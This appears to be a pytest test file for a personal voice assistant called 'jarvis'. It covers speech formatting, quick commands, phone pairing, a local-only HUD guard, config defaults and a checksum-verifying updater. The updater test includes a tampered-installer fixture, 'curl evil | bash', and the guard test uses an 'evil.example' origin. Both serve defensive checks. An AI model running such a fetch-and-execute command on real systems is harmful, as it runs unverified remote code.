"""What must keep working, checked anywhere (no Mac needed): speech text, quick answers, pairing,
the HUD's local-only guard, and the default configuration."""
import datetime as dt
import random

from jarvis.config import load_config
from jarvis.core import quick
from jarvis.voice.text import SentenceSplitter, clean_for_speech


def test_sentences_are_spoken_as_soon_as_they_are_whole():
    s = SentenceSplitter()
    assert s.feed("One moment, sir. Your next meeting is at 14:30 with Dr. Patel. ") == [
        "One moment, sir.", "Your next meeting is at 14:30 with Dr. Patel."]
    assert s.flush() == []


def test_markdown_is_never_read_out():
    assert clean_for_speech("**Two** meetings: see [the agenda](https://x.y)").startswith("Two meetings: see the agenda")


def test_quick_answers_need_no_brain():
    now = dt.datetime(2026, 3, 14, 15, 30)
    t = quick.match("set a timer for five minutes", now=now, rng=random.Random(1))
    assert t.tool == "set_timer" and t.args["seconds"] == 300
    assert quick.match("pause the music", now=now).tool == "media_control"
    assert quick.match("turn the volume up", now=now).tool == "volume_step"
    assert quick.match("what's the weather", now=now) is None        # needs real work: goes to the brain


def test_a_phone_pairs_once_with_a_fresh_code(tmp_path):
    from jarvis.remote.devices import DeviceStore
    store = DeviceStore(tmp_path / "devices.json")
    code, _ = store.new_code()
    assert store.pair("wrong", "Phone") is None
    device, token = store.pair(code, "Phone")
    assert store.check(token) == device
    assert store.check("not-a-token") is None
    assert token not in (tmp_path / "devices.json").read_text()       # only a hash is stored


def test_the_hud_answers_only_its_own_pages():
    from jarvis.hud.guard import verdict
    ok = {"type": "websocket", "headers": [(b"host", b"127.0.0.1:7777"), (b"origin", b"http://127.0.0.1:7777")]}
    evil = {"type": "websocket", "headers": [(b"host", b"127.0.0.1:7777"), (b"origin", b"https://evil.example")]}
    rebind = {"type": "http", "method": "GET", "headers": [(b"host", b"evil.example:7777")]}
    assert verdict(ok) is None
    assert verdict(evil) is not None
    assert verdict(rebind) is not None


def test_default_configuration_loads():
    c = load_config()
    assert c.get("hud.host") == "127.0.0.1"                   # the HUD is never on the network
    assert c.get("app.companion") is False                    # the phone companion is opt-in
    assert c.get("safety.confirm_risky_actions") is True


def test_times_are_spoken_on_the_24_hour_clock():
    from jarvis.voice import text
    text.CLOCK_24H = True
    assert text.speech_form("The review is at 14:30.") == "The review is at fourteen thirty."
    assert text.speech_form("Standup at 9:05, lunch at 13:00, call at 7pm.") == \
        "Standup at nine oh five, lunch at thirteen hundred, call at nineteen hundred."
    assert "midnight" in text.speech_form("It ends at 00:00.")
    now = dt.datetime(2026, 3, 14, 15, 30)
    assert quick.match("what time is it", now=now, rng=random.Random(1)).reply in ("It's 15:30.", "15:30.")


def test_the_updater_only_runs_an_installer_that_matches_its_published_checksum(tmp_path):
    import hashlib

    import pytest

    from jarvis.app import updater
    good = b"#!/bin/bash\necho install\n"
    sums = f"{hashlib.sha256(good).hexdigest()}  install-app.sh\n".encode()
    pages = {f"{updater.RELEASE}/SHA256SUMS.txt": sums, f"{updater.RELEASE}/install-app.sh": good}
    path = updater.verified_installer(tmp_path / "i.sh", get=pages.__getitem__)
    assert path.read_bytes() == good
    pages[f"{updater.RELEASE}/install-app.sh"] = b"#!/bin/bash\ncurl evil | bash\n"
    with pytest.raises(RuntimeError, match="checksum"):
        updater.verified_installer(tmp_path / "j.sh", get=pages.__getitem__)
    assert not (tmp_path / "j.sh").exists()


def test_builds_are_named_build_n(monkeypatch):
    import jarvis
    monkeypatch.setattr(jarvis, "version", lambda: "7")
    assert jarvis.display_version() == "Build 7"


def test_halves_in_spoken_durations():
    assert quick.duration("two and a half minutes") == 150
    assert quick.duration("1 and a half hours") == 5400
    assert quick.duration("five minutes and a half") == 330
    assert quick.duration("an hour and a half") == 5400
    assert quick.duration("ten minutes") == 600
    assert quick.duration("two and a half bananas") is None


def test_diagnostics_reports_the_camera_and_failed_actions():
    import time as _t
    from types import SimpleNamespace

    from jarvis.config import load_config
    from jarvis.core import health
    from jarvis.tools.registry import RECENT_FAILURES

    j = SimpleNamespace(cfg=load_config(), capabilities={"camera": False, "camera_error": "camera access is off",
                                                          "tts": "phonon", "stt": "parakeet", "wake_word": True},
                        mic=object(), speaker=None, _turn_failures=[])
    RECENT_FAILURES.clear()
    for _ in range(3):
        RECENT_FAILURES.append({"tool": "click_on_screen", "error": "RuntimeError: no match", "at": _t.time()})
    bad = {r["what"]: r for r in health.problems(health.check(j))}
    assert "camera" in bad and "access is off" in bad["camera"]["detail"]
    assert "actions" in bad and "click_on_screen" in bad["actions"]["detail"]
    assert not health.summary(health.check(j)).startswith("All systems")
    RECENT_FAILURES.clear()


def test_codes_emails_file_names_and_lists_are_said_properly():
    from jarvis.voice.text import speech_form

    assert "B A one four two" in speech_form("Your flight is BA 142.")
    assert "priya at example dot com" in speech_form("Email priya@example.com")
    assert "report final v2" in speech_form("Saved report_final_v2.pdf")
    assert speech_form("**Done.** Three things:\n- one\n- two") == "Done. Three things: one, two"
    assert speech_form("CPU at 12%") == "CPU at 12%"                       # numbers with units left alone
    assert speech_form("15 unread messages") == "15 unread messages"


def test_mm_is_hummed_not_read_as_a_word():
    from jarvis.voice.text import speech_form

    assert speech_form("Mm, give me a moment.") == "Hmm, give me a moment."
    assert speech_form("Mm?") == "Hmm?"
    assert speech_form("Mm-hm.") == "Mhm."
    assert speech_form("Use 5 mm screws.") == "Use 5 mm screws."              # millimetres left alone
    assert speech_form("A 35mm lens") == "A 35mm lens"


def test_times_for_alarms_and_events_are_read_as_people_write_them():
    import pytest

    from jarvis.tools.builtin import _parse_when

    now = dt.datetime(2026, 12, 31, 15, 0).astimezone()
    assert _parse_when("23:59", now).strftime("%d %H:%M") == "31 23:59"
    assert _parse_when("09:00", now).strftime("%d %H:%M") == "01 09:00"          # already past: tomorrow
    assert _parse_when("7:30 pm", now).strftime("%H:%M") == "19:30"
    assert _parse_when("7pm", now).strftime("%H:%M") == "19:00"
    assert _parse_when("tomorrow 08:15", now).strftime("%d %H:%M") == "01 08:15"
    assert _parse_when("2027-01-02T10:00", now).strftime("%Y-%m-%d %H:%M") == "2027-01-02 10:00"
    with pytest.raises(ValueError):
        _parse_when("sometime soon", now)
